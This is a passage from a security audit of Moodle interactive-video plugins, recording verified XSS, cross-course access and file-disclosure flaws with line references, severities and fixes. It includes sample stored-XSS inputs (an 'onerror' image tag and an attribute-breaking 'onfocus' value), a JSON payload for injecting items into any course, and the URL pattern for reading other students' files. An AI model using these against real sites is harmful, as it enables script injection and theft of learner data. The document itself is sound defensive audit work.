(d) main.js:251-259 — the closed-caption renderer builds `'<div class="cc-text">' + line + '</div>'` from `currentItem.original` (the raw `t`) and `.append()`s it into `#annotation-canvas .cc` on every `timeupdate`. This bypasses the Mustache template, so escaping (a) alone would not close it.
(e) main.js:873-886 — the editor row builder interpolates `value="${item.s}"`, `value="${item.e}"` into input attributes and `${item.t}` into a `<textarea>` body.
(f) main.js:980-993 and 1029-1038 — the edit-mode caption preview repeats sink (d) against the textarea value.

REMOVE sink (c) (main.js:167-170, `data-lang="${caption.code}"`). It is not reachable: `main.js:136` calls `langDisplay.of(lang.code)` inside the same `languages.map`, outside the try/catch that wraps only the `Intl.DisplayNames` constructor (`:96-100`). `Intl.DisplayNames.prototype.of()` throws `RangeError` on any string that is not a structurally valid language tag, so a `code` containing a quote, angle bracket or space aborts `init()` before the CC-menu build at :167 and before the `timeupdate.CC` handler registers at :238. Only `[A-Za-z0-9-]` tags survive to that line, and they cannot break the attribute. The template's own use, `data-code="{{code}}"` at panel.mustache:36, is an escaped double-stash.

Exploitation (standalone, verified): a user with `mod/interactivevideo:addinstance` on the course — the capability `base_form::check_access_for_dynamic_submission()` actually requires (`classes/form/base_form.php:44`), not `:edit` as the finding stated; both are editingteacher by default — adds a transcript language and either uploads an `.srt` whose cue text is `<img src=x onerror=…>` (parsed verbatim at main.js:790-803, stored at :818) or types it into the editor textarea (saved verbatim into `text1` at main.js:914-927). Every subsequent viewer holding only `:view` receives it through `get_items` and executes it when the panel renders (panel.mustache:70) or when playback reaches the cue (main.js:255). Setting `s` to `" autofocus onfocus=… x="` fires in the session of whoever opens the language editor (main.js:880).

Mitigating context the finding omitted: `db/access.php` declares `riskbitmask => RISK_XSS` on both `mod/interactivevideo:addinstance` and `mod/interactivevideo:edit`, so a teacher injecting script into their own course is within Moodle's declared risk model — the same reasoning this repo already applied to the `startscreen.mustache` posterimage finding, which it also rated medium. What keeps it a real defect is that Moodle's convention is to clean on output (`format_text`) unless the text is trusted, and nothing on this path does; the escalation of interest is a site administrator opening the activity.

The cross-course variant depends on finding 1 (base_form taking its context from the caller at `classes/form/base_form.php:35-38` and `:43-45` while `annotationid`/`courseid` come from form data at `:65-69` and are written at `:171-175`) and should be scored there, not here.

**Severity:** none — medium stands, but rest it on the standalone teacher→viewer stored XSS, not on the chained cross-course case

Read: local_ivtranscript templates/panel.mustache, classes/form.php, classes/main.php, and amd/src/main.js recovered from amd/build/main.min.js.map (amd/src/ is absent from the checkout — cite the map path as the finding does). Mod side read at interactivevideo (branch main): ajax.php:109-122, locallib.php:94-113, view.php:128, classes/form/base_form.php:35-179, db/access.php.

Five of the six sinks and the whole server-side path hold exactly as claimed. Corrections: (1) sink (c) is dead — Intl.DisplayNames.of() throws RangeError on any non-well-formed tag at main.js:136, before the render, and the template escapes `code` at panel.mustache:36; (2) locallib range is 94-113 not 93-112; (3) the submit capability is :addinstance (base_form.php:44), not :edit; (4) both capabilities carry RISK_XSS, which the finding did not mention and which is the main argument against escalating above medium.

Line-level evidence for the refuted sub-claim:
  main.js:96-100  try { langDisplay = new Intl.DisplayNames([locale], …) } catch (e) { … }   <- catch covers the CONSTRUCTOR only
  main.js:135-141 languages.map(lang => { let name = langDisplay.of(lang.code); … })          <- uncaught; throws on a payload code
  main.js:167-170 data-lang="${caption.code}"                                                  <- never reached with a payload

</details>

---

### [local_ivvideotrack] ajax.php get_advanced_report: cross-course read of any activity's aggregate report, plus unauthenticated row insertion

**Where:** `ivvideotrack/ajax.php:48-70`  
**Verification verdict:** CONFIRMED (high confidence)

cmid (instance id) and annotationid are request parameters used as the whole lookup key; the matching row is echoed, and when none exists one is inserted. No capability check and no context derivation. The check-then-insert has no unique index behind it.

**How it fails:** Any authenticated user POSTs action=get_advanced_report with any cmid/annotationid pair and reads the activity's aggregate watch statistics (per-track views, cumulative time spent, completion counts) for any course on the site — teacher-facing report data, since the plugin surfaces it only in displayReportView (amd/src/main.js:2195-2222). The response also hands back the row id, which is precisely the id update_advanced_report writes by. Naming a non-existent pair inserts an unbounded number of junk rows into interactivevideo_log, which is also a cheap storage-exhaustion loop.

**Suggested fix:** Resolve the cm from cmid, require_login on it and require mod/interactivevideo:viewreport before reading; create the row only on the authoring path, and look it up by the annotation row's own instance rather than by a caller-supplied cmid.

<details><summary>Independent verification</summary>

**Correction from the verifier:** ajax.php:48-70 (get_advanced_report) takes cmid (interactivevideo instance id) and annotationid as PARAM_INT request parameters and uses the pair as the whole lookup key against interactivevideo_log, echoing the matching row and inserting a placeholder row when none matches. The file has no capability check and no context derivation of any kind; the only guards are require_sesskey() (:27) and a bare require_login() (:28). Corrections to the original write-up: (1) the insertion is NOT unauthenticated — those two guards run before the switch for every action, so the attacker needs any site session (any authenticated account, including a guest session where guest login is enabled), not none; (2) the claim that the response "hands back the row id, which is precisely the id update_advanced_report writes by" is true but not load-bearing — update_advanced_report (:71-72) reads `id` as a direct PARAM_INT, so it is reachable by enumeration without ever calling get_advanced_report. Everything else stands: no unique index exists behind the check-then-insert (install.xml declares only the non-unique cmiduserid index), and the insert cannot fail on schema grounds because every NOT NULL column of interactivevideo_log carries a DEFAULT (userid defaults to 0), so unbounded distinct cmid/annotationid pairs each create a junk row. The report payload is real teacher-facing data: main.js:2194-2222 (source recovered from amd/build/main.min.js.map — this checkout ships no amd/src) parses text1 into per-track views, timespent and ucompleted, and displayReportView is only reached from mod_interactivevideo/amd/src/report.js:633,642, the instructor report page. Note the same endpoint is also called on the learner playback path (main.js:192-206) purely to obtain the row id, so students in the course legitimately receive the aggregate too — the defect is that the cmid/annotationid pair is honoured for any activity on the site.

**Severity:** Raise medium -> high. The rubric's critical band is "any-authenticated-user write/read across courses", which this literally is (bare require_login, no enrolment required anywhere), but the read is non-PII aggregate counters and the write is an empty placeholder row, so high is the honest placement rather than critical — and above the claimed medium, since no course capability is needed at all.

Verification path: read all of ivvideotrack/ajax.php (161 lines, every guard before the cited case is lines 26-31); confirmed line numbers 48-70 exactly. Checked mod_interactivevideo/db/install.xml interactivevideo_log for a unique index (none — only KEYS plus non-unique cmiduserid) and for NOT NULL columns lacking defaults (none — the insert succeeds). Confirmed cmid semantics via amd/src/type/base.js:751 (`cmid: this.interaction`) and the install.xml column comment. The plugin ships no amd/src directory, only amd/build; extracted sourcesContent from main.min.js.map to read the JS. Metadata in the report is accurate: version.php declares release 1.3.1, version 2026080500, supported [400,502]. Adjacent, out of scope for this finding but visible in the same file and worth separate write-ups: update_advanced_report (:71-108) writes text1 of any interactivevideo_log row by caller-supplied id; get_log (:109-133) and get_completiondetails (:141-149) take userid from the request; update_progress (:150-181) rewrites interactivevideo_completion.completiondetails keyed on caller-supplied cmid+userid with no completion lock; update_state (:33-47) builds a completion_info from a caller-supplied courseid paired with a cm resolved from a different caller-supplied instance id, and dereferences $cm without checking it resolved.

</details>

---

### [local_ivvideotrack] classes/form.php inherits the caller-supplied-context authorisation shape from base_form and writes interactivevideo_items and file areas by ids from form data

**Where:** `ivvideotrack/classes/form.php:116-138 (with mod base_form.php:34-45 and :66-68)`  
**Verification verdict:** CONFIRMED (high confidence)

The capability check is inherited from \mod_interactivevideo\form\base_form, which builds the context from $this->optional_param('contextid') and requires mod/interactivevideo:addinstance there (base_form.php:35-45). This subclass then deletes and re-saves files in $fromform->contextid (:123-133) and calls $DB->update_record('interactivevideo_items', $fromform) keyed on $fromform->id (:136) — both values arriving as form data. On the submit leg core does not resend the JS args, so contextid and id are ordinary editable hidden inputs.

**How it fails:** A teacher who legitimately holds mod/interactivevideo:addinstance in course A opens the videotrack edit form there, then edits the posted contextid/id: the access check passes against course A's context while update_record rewrites an interactivevideo_items row belonging to an interaction in course B, and delete_area_files/file_save_draft_area_files act in whichever context was supplied. This is the same shape the mod's four dynamic forms were fixed for; base_form is still open upstream (tracked as item 1 in the mod's own notes), and every content type extending it inherits it, this one included.

**Suggested fix:** Once base_form derives its context from the object (resolve the interactivevideo_items row from id, take the cm from its annotationid/instance, check mod/interactivevideo:edit on that context), this subclass must stop reading $fromform->contextid and use the derived context for both file operations.

<details><summary>Independent verification</summary>

**Correction from the verifier:** classes/form.php:116-138 inherits the caller-supplied-context authorisation shape from \mod_interactivevideo\form\base_form and writes interactivevideo_items by an id that no check constrains. The context comes from $this->optional_param('contextid') (base_form.php:35-38) and mod/interactivevideo:addinstance is required there (base_form.php:43-45); local_ivvideotrack\form overrides neither hook. On the submit leg contextid/id/annotationid/courseid/cmid arrive as hidden inputs declared at base_form.php:212-228 and returned by get_data() — NOT via set_data_default(), which only runs on the display leg (and whose id sources are :64-69, not :66-68). All four are real columns of interactivevideo_items (db/install.xml:40-63), so update_record writes them verbatim. Two corrections to impact: (a) the file operations at form.php:123-134 are NOT a cross-context primitive — they use $fromform->contextid, the same value the capability gated, so the attacker can only write file areas where they already hold addinstance; (b) the actual primitive is the row write on the ungated $fromform->id (base_form.php:171 and again form.php:136), plus annotationid, which allows re-homing an existing interaction into any interactivevideo instance site-wide, or with id=0 inserting a brand-new interaction into one (base_form.php:175). The residual file effect is that the victim course's row is left pointing at pluginfile URLs in the attacker's context.

**Severity:** none — medium is correct. A real capability (mod/interactivevideo:addinstance, CONTEXT_COURSE, editingteacher/manager per db/access.php:31-37) is required, but it is checked against a caller-chosen context while the write is keyed on a different caller-chosen id. Not high, because a user holding :view only cannot reach it.

Verified by reading: ivvideotrack/classes/form.php (full file — no override of get_context_for_dynamic_submission or check_access_for_dynamic_submission; standard_elements(false) called at :149 so the hidden ids are present; validation() at :611-619 adds no capability check); interactivevideo/classes/form/base_form.php:35-45, :163-179, :212-228 (still unfixed on main, consistent with item 1 of the repo's own open-findings list); moodle 5.1 core: lib/formslib.php:578-597 (optional_param reads _ajaxformdata first); moodle 5.1 core: lib/form/classes/dynamic_form.php:51-73 (_ajaxformdata set from WS payload, then validate_context + check_access run against it — no independent authority); moodle 5.1 core: lib/form/classes/external/dynamic_form.php:53-75 (parse_str of caller-supplied formdata; accepts any dynamic_form subclass by name, so any authenticated user can instantiate local_ivvideotrack\form); interactivevideo/db/install.xml:35-64 and db/access.php:31-37.

Refutation attempts that failed: (1) no subclass override of either access hook; (2) no capability re-check in validation() or pre_processing_data(); (3) update_record's column filter does not drop annotationid/courseid/cmid/contextid — all are declared columns; (4) the external function imposes no per-class allowlist beyond is_subclass_of(dynamic_form).

Scope note for the parent agent: this is not a local_ivvideotrack defect in origin. Every content type extending \mod_interactivevideo\form\base_form inherits the identical shape; local_ivvideotrack merely adds a second update_record and file-area writes on top. Fixing base_form (derive the cm from the item row / annotationid via interactivevideo_util::resolve_instance_context() and force the ids onto the payload) closes it here and in the other thirteen companions at once, and the fix must be regression-tested against all of them per the mod's dependants trap. tests/dynamic_form_context_test.php in the mod repo shows the proof pattern.

</details>

---

## LOW

Listed compactly; each was reported by the audit pass but not put through the refutation pass.

| Plugin | Finding | Where |
|---|---|---|
| `local_ivanalytics` | Completion state is recalculated against a fabricated course object built from a request value | `ivanalytics/classes/external/save_progress.php:136-144` |
| `local_ivanalytics` | No capabilities declared and none checked anywhere in the plugin | `ivanalytics/db/:n/a — db/access.php does not exist` |
| `local_ivanalytics` | No privacy provider at all | `ivanalytics/classes/:n/a — classes/privacy/ does not exist` |
| `local_ivanalytics` | The guest branch of save_progress dereferences an array as an object and always fatals | `ivanalytics/classes/external/save_progress.php:82-87` |
| `local_ivanalytics` | reportView HTML is concatenated from request values and rendered unescaped in the instructor report | `ivanalytics/classes/external/save_progress.php:119-120` |
| `local_ivaudiotrack` | Audio files bleed across courses: file_save_draft_area_files is called with draft itemid 0, a per-user bucket that is never purged | `ivaudiotrack/classes/form.php:65-74 (and 36-45 on the load leg)` |
| `local_ivaudiotrack` | No privacy provider at all, and no declaration of the purchase email sent to the licence server | `ivaudiotrack/version.php:whole plugin - classes/privacy/ does not exist` |
| `local_ivaudiotrack` | Upload modal authorises against a caller-supplied context and echoes internal file state back in the web service response | `ivaudiotrack/classes/upload.php:35-38, 43-45, 96-130` |
| `local_ivaudiotrack` | main::get_content fatals on any content that is not a JSON array, and trusts the contextid/id handed to it | `ivaudiotrack/classes/main.php:56-77 (json_decode at 68, array_map at 69-73, contextid/id at 62-65)` |
| `local_ivcourseactivity` | Cross-user read is gated only on moodle/grade:viewall at course level, with no group check and no participation check on the requested userid | `classes/external/get_info.php:82-87, 90, 111, 129` |
| `local_ivcourseactivity` | External function performs no validate_context() and calls require_login without preventredirect | `classes/external/get_info.php:80, 126-127` |
| `local_ivcourseactivity` | No privacy provider of any kind | `classes/ (classes/privacy/ absent):n/a — plugin ships no classes/privacy directory` |
| `local_ivcourseactivity` | Triple-stash interpolation into a data attribute in the activity selector template | `templates/modselector.mustache:33, 36, 39` |
| `local_ivcourseactivity` | get_fast_modinfo runs before require_login, giving a site-wide course/cmid existence oracle | `classes/external/get_info.php:71-80` |
| `local_ivform` | The learner submission form gates on an editing capability against a caller-supplied context, so students cannot submit and the check constrains nothing that matters | `ivform/classes/submitform_form.php:45-48, 179-186` |
| `local_ivform` | form_fields\base and its 18 subclasses check a capability against a caller-supplied contextid | `ivform/classes/form_fields/base.php:42-45 (context from contextid), 58-66 (capability against it), 74-75 and 238-248 (annotationid/cmid from form data), 169-176 (editor_options bound to that context), 186 (fields from form data)` |
| `local_ivform` | null_provider declared while the plugin stores learner uploads in a file area nobody exports or deletes | `ivform/classes/privacy/provider.php:28-38 (implements null_provider, get_reason at :35-37); lang/en/local_ivform.php:157; the writes are at classes/submitform_form.php:1095-1101 and :1002/:1110` |
| `local_ivplaylist` | No db/access.php and no privacy provider | `ivplaylist/db/services.php:30-38 (missing files: db/access.php, classes/privacy/provider.php)` |
| `local_ivplaylist` | Unprefixed global functions and unguarded array dereferences in ajax.php and the form | `ivplaylist/ajax.php:307 and 360 (global functions); 377-379; and ivplaylist/classes/form.php:108-111` |
| `local_ivplaylist` | Write-shaped web service declared as type read and published to the mobile service | `ivplaylist/db/services.php:31-37` |
| `local_ivplaylist` | format_text action renders arbitrary caller HTML with noclean in course context, reachable anonymously on the front page | `ivplaylist/ajax.php:290-293` |
| `local_ivpoll` | A non-module contextid is accepted, letting the caller choose the context the capability is evaluated in | `ivpoll/classes/external/submit_poll.php:81-91 (identical at classes/external/get_results.php:98-116)` |
| `local_ivpoll` | CSV export writes unquoted-formula-capable fields into the downloaded report | `ivpoll/amd/build/utils.min.js.map (embedded source utils.js):463, 475-478, 493-500` |
| `local_ivpoll` | Player and template render item-authored HTML unescaped, with a variable named as though it were escaped | `ivpoll/amd/build/utils.min.js.map (embedded source utils.js):529-539 (safeLabel at :530, sink at :539); templates/player.mustache:47, 49` |
| `local_ivpoll` | The module type is never constrained, so table names are built from whatever module the context names | `ivpoll/classes/helper.php:36-38; callers at classes/external/submit_poll.php:90/97/100 and classes/external/get_results.php:107/118-119` |
| `local_ivpoll` | get_results tests a capability that does not exist, silently reducing the gate to moodle/grade:viewall | `ivpoll/classes/external/get_results.php:111-112` |
| `local_ivpoll` | null_provider declared while the plugin defines and writes per-user poll responses | `ivpoll/classes/privacy/provider.php:28-37` |
| `local_ivquestion` | Hardening: unescaped teacher HTML paths in the report and answer rendering | `ivquestion/amd/src/utils.js and amd/src/question-behavior.js (recovered from the build source maps):utils.js:207-214 (stripHtml innerHTML sink); question-behavior.js:189-193 (raw feedback append, contrast with :171-175 which routes through formatText)` |
| `local_ivquestion` | Item writes bypass the mod's iv_items_by_cmid cache, leaving stale interactions served to learners | `ivquestion/classes/form.php:form.php:68, :72, :85 (writes); mod cache read at locallib.php:93-101, invalidation only at mod ajax.php:534-539, triggered only by amd/src/editannotation.js:866-879` |
| `local_ivquestion` | No privacy provider although the plugin persists learner responses | `ivquestion/:no classes/privacy/provider.php exists; data written via utils.js:163 -> mod type/base.js:1107 -> mod locallib.php:705-730 (interactivevideo_log.text1) and locallib.php:649-663 (interactivevideo_completion.completiondetails)` |
| `local_ivquestion` | helper::validation() calls count() on json_decode output without checking it, fataling on malformed text1 | `ivquestion/classes/helper.php:helper.php:290-300 (decode at :294, count at :295); reached from form.php:144-146 and fbform.php:143-145` |
| `local_ivquestion` | settings.php registers a setting whose validation makes a blocking outbound call on every save | `ivquestion/settings.php:settings.php:26-38 (registration at :34-37); behaviour in mod classes/admin_setting_ivpurchaseemail.php:136-153` |
| `local_ivquiz` | No privacy provider at all | `ivquiz/classes:n/a — classes/privacy/ does not exist` |
| `local_ivquiz` | No require_login for the module the request actually acts on, so activity visibility and availability are never evaluated | `ivquiz/ajax.php:36 and 173-185` |
| `local_ivquiz` | Report CSV export builds fields by string concatenation without quote escaping or formula neutralisation | `ivquiz/amd/build/utils.min.js.map:embedded utils.js:592-623` |
| `local_ivquiz` | generate_question accepts any context id and enforces no server-side prompt limit | `ivquiz/ajax.php:119-145` |
| `local_ivquiz` | question-edit.mustache interpolates question text unescaped into a title attribute | `ivquiz/templates/question-edit.mustache:27` |
| `local_ivquiz` | questionform takes its context from the caller | `ivquiz/classes/questionform.php:35-52` |
| `local_ivreaction` | No privacy provider and no capability declarations, for a plugin that stores per-user content and sends messages | `db/services.php:whole plugin: no classes/privacy/provider.php, no db/access.php` |
| `local_ivreaction` | init() reads group membership and comment counts for an arbitrary course and course module | `classes/external/post.php:119-208 (modinfo 128-130, groups 133-148, counts 159-208)` |
| `local_ivtranscript` | Install/uninstall rewrite the shared enablecontenttypes setting with an unguarded read-modify-write and self-enable without admin action | `ivtranscript/db/install.php:db/install.php:32-39; db/uninstall.php:24-31` |
| `local_ivtranscript` | No privacy provider at all — plugin declares nothing to the privacy subsystem | `ivtranscript/version.php:whole plugin; classes/ contains only form.php and main.php — no classes/privacy/provider.php exists` |
| `local_ivtranscript` | Transcript visibility, searchability, clickability and seek-prevention are enforced only in the browser; the full transcript ships to every viewer regardless | `ivtranscript/amd/build/main.min.js.map:embedded amd/src/main.js:80, 262-265, 278-285, 299-302, 314-322, 392-396, 402-410` |
| `local_ivvideotrack` | Author-controlled content fields reach HTML through template literals and an AMD module path | `ivvideotrack/amd/build/main.min.js.map (embedded amd/src/main.js):402-407, 1068-1070, 906/925, 1304 and 1888` |
| `local_ivvideotrack` | Learner-controlled progress value lands inside a style attribute in the teacher's report | `ivvideotrack/templates/video-item-menu.mustache:55 (fed from amd/src/main.js:2372-2377)` |
| `local_ivvideotrack` | No privacy provider at all | `ivvideotrack/version.php:1-36 (absence of classes/privacy/provider.php)` |
| `local_ivvideotrack` | classes/upload.php checks a capability in a context the caller chose | `ivvideotrack/classes/upload.php:35-45` |

---

## Refuted during verification

One candidate did not survive, recorded so it is not re-reported later.

- **[local_ivpoll]** The update path lets a learner overwrite the mod's own completion-detail log row and repoint its cmid/completionid — REFUTED — the victim row the claim depends on is never created for a poll interaction.

What holds:
- helper.php:204-211 does accept any log row on userid + annotationid + char1 === 'poll'; it does NOT call is_poll_vote_log_row(), the only check that inspects text1 shape.
- submit_poll.php:111,113 do write cmid and completionid raw from the request, unvalidated against the resolved $cm. char1/annotationid/userid are also rewritten but to values the guard already forced, so only cmid, completionid, text1 and timemodified actually change.

What breaks the claim:
1. The mod's completion-detail in

---

## Findings from 2026-08-11 that still stand

These are against plugins that did **not** change on 2026-08-14, so the code they describe is still
the code on disk. The remaining 2026-08-11 findings — against `ivreaction`, `ivform`, `ivanalytics`,
`ivpoll` and `ivquiz` — are superseded by the re-audit above, which confirms them at current line
numbers.

### [local_ivannotation] local_ivannotation add and local_ivanalytics add: create interaction items in any course with only require_login()

**Where:** `moodle-local_ivannotation/classes/external/add.php:80`  
**Verification verdict:** CONFIRMED

execute() calls require_login() and nothing else -- no validate_context(), no require_capability('mod/interactivevideo:edit'|':addinstance'), no check that $data['courseid'], $data['cmid'] or $data['annotationid'] relate to anything the caller may edit. Line 63 reads the course's interactivevideo_defaults row using the payload's courseid, then line 80 inserts the merged payload into interactivevideo_items. Every column of the new interaction comes from the request. local_ivanalytics/classes/external/add.php:79 is byte-for-byte the same pattern for type='analytics'. Creating an interaction is otherwise an authoring action gated by mod/interactivevideo:edit; these two endpoints bypass that gate entirely. Both are ajax=true (local_ivannotation/db/services.php, local_ivanalytics/db/services.php:31).

**How it fails:** A student calls local_ivannotation_add with annotationdata={"courseid":<any course>,"cmid":<any cm>,"annotationid":<any instance>,"contextid":<any>,"title":"...","text1":"..."}. A new interaction appears in an interactive video in a course they are not enrolled in, rendered to every learner who plays that video; with type='analytics' it also silently changes what the watchedpercentage completion rule measures for that activity.

<details><summary>Independent verification</summary>

Verified end to end; the candidate holds, with two nuances that do not break the attack.

1. The endpoint really is ungated.
ivannotation/classes/external/add.php:52-85 — `execute()` calls `self::validate_parameters()` (line 55) and `require_login()` (line 59), then nothing. No `validate_context()`, no `require_capability()`, no lookup tying `$data['annotationid']` to anything the caller may edit. Line 62 takes `$courseid` straight from the decoded payload, line 80 inserts the merged payload into `interactivevideo_items`.
ivanalytics/classes/external/add.php:52-84 is the same code with `type = 'analytics'` (line 76) and the insert at line 79.
Both are registered `'ajax' => true` (local_ivannotation/db/services.php:31-38, local_ivanalytics/db/services.php:31-37), so any authenticated session can reach them through /lib/ajax/service.php with a valid sesskey. Core does not enforce `validate_context()` — `external_api::validate_context()` (moodle-501/public/lib/external/classes/external_api.php:495) is only a helper, `call_external_function` never checks that it ran, and capabilities listed in db/services.php are informational anyway (none are listed here).

2. The privilege boundary being bypassed is real, and the in-tree sibling proves it.
`mod/interactivevideo:edit` is CONTEXT_MODULE, archetypes manager + editingteacher only (db/access.php:41-49) — students do not hold it. The canonical authoring path enforces it: classes/form/base_form.php:43-44 `check_access_for_dynamic_submission()` calls `require_capability('mod/interactivevideo:addinstance', ...)` before the insert at line 175. The structurally identical in-tree endpoint plugins/skipsegment/classes/external/add_skip.php:60-63 does `require_login()` + `validate_context()` + `require_capability('mod/interactivevideo:edit', $context)` before its insert at line 79. The two local_iv* copies dropped exactly that block.

3. The cmid-means-instance-id trap does not rescue this; it makes the target easier.
Items are read solely by `annotationid` = the interactivevideo instance id: locallib.php:100 `get_records('interactivevideo_items', ['annotationid' => $interactivevideo])`, and custom_completion.php:86-91 does the same with `$cm->instance`. `annotationid`, `cmid` and `courseid` are never derived server-side in add.php — all three come from the JSON payload, and `interactivevideo_defaults` has no cmid/annotationid column (db/install.xml:158-181), so even when a defaults row exists it cannot correct them. The attacker only needs a sequential instance id.

4. The insert succeeds and the row is consequential.
Every column of interactivevideo_items is nullable or has a DEFAULT (db/install.xml:37-64), so a minimal payload inserts cleanly; `insert_record` silently drops payload keys that are not columns. `hascompletion`, `xp`, `title`, `completiontracking`, `char1-3`, `text1-3`, `advanced`, `requiremintime` are all attacker-set. Both endpoints force `timestamp = -1`, and custom_completion.php:93-95 admits any item with `timestamp < 0` and `hascompletion == 1` into the completion denominator — so a student-injected row with `hascompletion:1` joins the required-item set of an activity they cannot complete, permanently blocking activity completion for the whole class, and feeds the XP/grade totals. The defaults lookup uses the payload's `courseid` independently of the target `annotationid`, so the attacker can point `courseid` at a course with no defaults row to keep `hascompletion` under their own control while `annotationid` targets a video in a different course.

Nuances worth recording in the fix, neither of which refutes the finding:
- Visibility is not instantaneous. `iv_items_by_cmid` (db/caches.php:37-42) has no TTL and is only invalidated by capability-gated paths (ajax.php:170, ajax.php:534-539 `update_ivitems_cache` which itself requires `mod/interactivevideo:edit`, manage.php:157, lib.php:409/867). If the target instance is already cached the injected row surfaces after the next teacher edit or cache purge — routine, but not attacker-timed. The DB row exists regardless, and custom_completion reads through the same cache.
- `annotationdata` is PARAM_TEXT, whose cleaner ends in `strip_tags` (moodle-501/public/lib/classes/param.php:838+), so JSON survives intact but tag-bearing payloads are stripped — this is item injection and completion/grade corruption, not a clean stored-XSS vector. ivannotation additionally forces `content = ''` (add.php:77).
- `local_ivanalytics_add` has no caller anywhere in the tree (only its db/services.php declaration); it is dead client-side but fully live as an endpoint, which if anything argues for deleting it rather than gating it.

Severity high, not critical: any authenticated user site-wide, no enrolment in the target course required, but impact is content/completion integrity rather than data disclosure or code execution.

</details>

---

---

### [mod_flexbook] flexbook_pluginfile is a verbatim copy of the same unchecked serving logic

**Where:** `moodle-mod_flexbook/lib.php:403`  
**Verification verdict:** CONFIRMED

mod_flexbook, which extends interactivevideo_util and shares its log/file model, carries a byte-for-byte copy of interactivevideo_pluginfile(): the same 'public'/'posterimage' anonymous bypass at line 405, the same unvalidated itemid at line 409, the same $fs->get_file()/send_stored_file() pair at lines 418-424. Its log-scoped areas are populated the same way — mod_flexbook/lib.php:365 lists 'attachments', util.php:650/1209/1248/1287 delete attachments/text1-3 per log row, and local_ivform writes learner submissions into mod_flexbook/text1/<log id> whenever isflexbook is true (submitform_form.php:60, 1094-1100). Any fix applied to mod_interactivevideo must land here in the same change, otherwise the identical leak stays open through the flexbook path, including via the isflexbook=true branch of both local_ivform web services.

**How it fails:** Student A, enrolled in a course containing a flexbook, requests /pluginfile.php/<flexbook module contextid>/mod_flexbook/text1/<Student B's log id>/<filename> and receives B's submitted file; require_login($course, true, $cm) is the only check and A passes it. Equivalently, calling local_ivform_download_submission_files with isflexbook=true returns the same files as a zip with no check at all.

<details><summary>Independent verification</summary>

I tried to refute this and could not. Every line reference is exact and every link in the chain holds.

**1. The code is a verbatim copy, and the checks are what the candidate says.**
`mod_flexbook/lib.php:403-425` is byte-identical to `mod_interactivevideo/lib.php:495-516` apart from the component string and the docblock. Line 405: `if ($filearea != 'public' && $filearea != 'posterimage') { require_login($course, true, $cm); }`. Line 409: `$itemid = array_shift($args);` — taken raw from the URL, never compared against a log row, a userid, or a capability. Lines 418-424: `$fs->get_file($context->id, 'mod_flexbook', $filearea, $itemid, ...)` then `send_stored_file()`. There is no ownership check of any kind between the itemid and the caller. Note also that the second argument to `require_login` is `$autologinguest`, so on a guest-accessible course the audience is wider than "enrolled student".

**2. Core does not save it.** I read the dispatch in `moodle 5.1 core: lib/filelib.php:5309-5319`: for a `mod_*` component, core handles only the `intro` filearea itself and then calls `$filefunction($course, $cm, $context, $filearea, $args, ...)` with the comment "it must send the file and terminate". For `text1`/`text2`/`text3`/`attachments` the plugin function is the *only* authorisation. So this is not a case of core already preventing it.

**3. The fileareas really do hold per-learner data keyed by log id.** `mod_flexbook/lib.php:361-370` (`flexbook_get_file_areas`) lists `attachments`, `text1`, `text2`, `text3`. `mod_flexbook/classes/util.php:650-653`, `1209-1212`, `1248-1251`, `1287-1290` all delete those areas with `$log->id` as the itemid, and `flexbook_log` has a `userid` column (`db/install.xml:97`), so rows are per-user. `util.php:1556-1558` + `process_text()` at `util.php:1573-1587` rewrite pluginfile URLs for those areas using `$record->id`. Confirms itemid == log id, not a cmid — the cmid-means-instance-id trap does not apply here and the candidate did not fall into it.

**4. The writer exists.** `ivform/classes/submitform_form.php:996` sets `$filecomponent = $isflexbook ? 'mod_flexbook' : 'mod_interactivevideo'`, and lines 1094-1100 call `file_save_draft_area_files($newdraftitemid, $data['contextid'], $filecomponent, 'text1', $data['id'])` — learner file uploads land in `mod_flexbook/text1/<log id>` at the module context. `is_flexbook_submission()` at line 948 also auto-detects flexbook from the context's modname, so the branch is reachable without the client even setting the flag.

**5. The one plausible mitigation — needing the filename — is closed by the same package.** `local_ivform/classes/external/get_log.php:61-105` takes an arbitrary `userid` parameter, does `$DB->get_record($table, ['userid' => $params['userid'], ...])`, and returns the record with `file_rewrite_pluginfile_urls(..., 'text1', $record->id)` applied. Its only check is `validate_parameters` at line 63 — I grepped both external classes and there is **no** `require_login`, **no** `validate_context`, **no** `require_capability`. So Student A asks for Student B's record, gets B's log id and the exact filenames, and then fetches the file through the unguarded `flexbook_pluginfile`. The failure scenario holds end to end at enrolled-student privilege.

**6. The zip half of the claim is also true, and is worse than stated.** `download_submission_files.php:70-96` takes `contextid` and `submissionid` (or a list of ids in `options`) straight from the caller and calls `$fs->get_area_files($contextid, $filecomponent, 'text1', $submissionid, ...)` with no authorisation whatsoever — same grep result, only `validate_parameters`. Registered `ajax => true` in `db/services.php:38-44`, so any authenticated site user (not merely a course participant) can pull any submission's files as a zip from any context, with `isflexbook` selecting the component. That is a distinct defect living in local_ivform rather than in `lib.php:403`, which is why I am not raising this finding above high — but it should be fixed in the same change.

**Not previously closed.** The "already audited and fixed" list covers `ajax.php` context derivation, the completion/log IDORs, `get_logs_by_userids`, SSRF, `format_text`, VdoCipher, `fragment_getcontent`, `quick_edit_field` and the JS escaping. Pluginfile file serving appears nowhere in it, and mod_flexbook is a separate repository that received none of that remediation.

Severity high is correct: cross-user disclosure of learner submission files, reachable by any enrolled participant, with the listing endpoint needed to enumerate it sitting unauthenticated in the same plugin family. The fix must land in `mod_flexbook/lib.php:403` and `mod_interactivevideo/lib.php:495` in the same change — resolve the log row from `$itemid`, verify it belongs to this `$cm`, and require either `$log->userid == $USER->id` or the module's viewreport capability — and the two local_ivform external functions need `require_login` + `validate_context` + a capability gate independently.

</details>

---

---

### [local_ivannotation] Attribute-injection XSS in the colour-picker labels of the annotation item forms

**Where:** `moodle-local_ivannotation/classes/items/hotspot.php:130`  
**Verification verdict:** PARTIALLY-CONFIRMED

The 'color' form element's label is built by concatenating $this->optional_param('color', '#fff', PARAM_TEXT) into a style attribute: '<span class="color-picker" style="background-color: ' . <param> . '"><input type="color"></span>'. Labels are emitted as raw HTML by moodleform, and PARAM_TEXT strips tags but preserves quotes, so the value can close the attribute and the span and open a new element. The same construction appears in local_ivannotation items shape.php:161,174, text.php:153,182,191 and textblock.php:196,229,238, and in local_ivinlineannotation items hotspot.php:128, shape.php:149,162, text.php:142,157,166 and textblock.php:183,215,224. set_data_for_dynamic_submission() populates the parameter from the stored item value, so a colour persisted by one author fires when another author reopens the item. The forms are gated on mod/interactivevideo:addinstance, so both the attacker and the victim are content authors -- but the item can also arrive in another course through the import/paste flow.

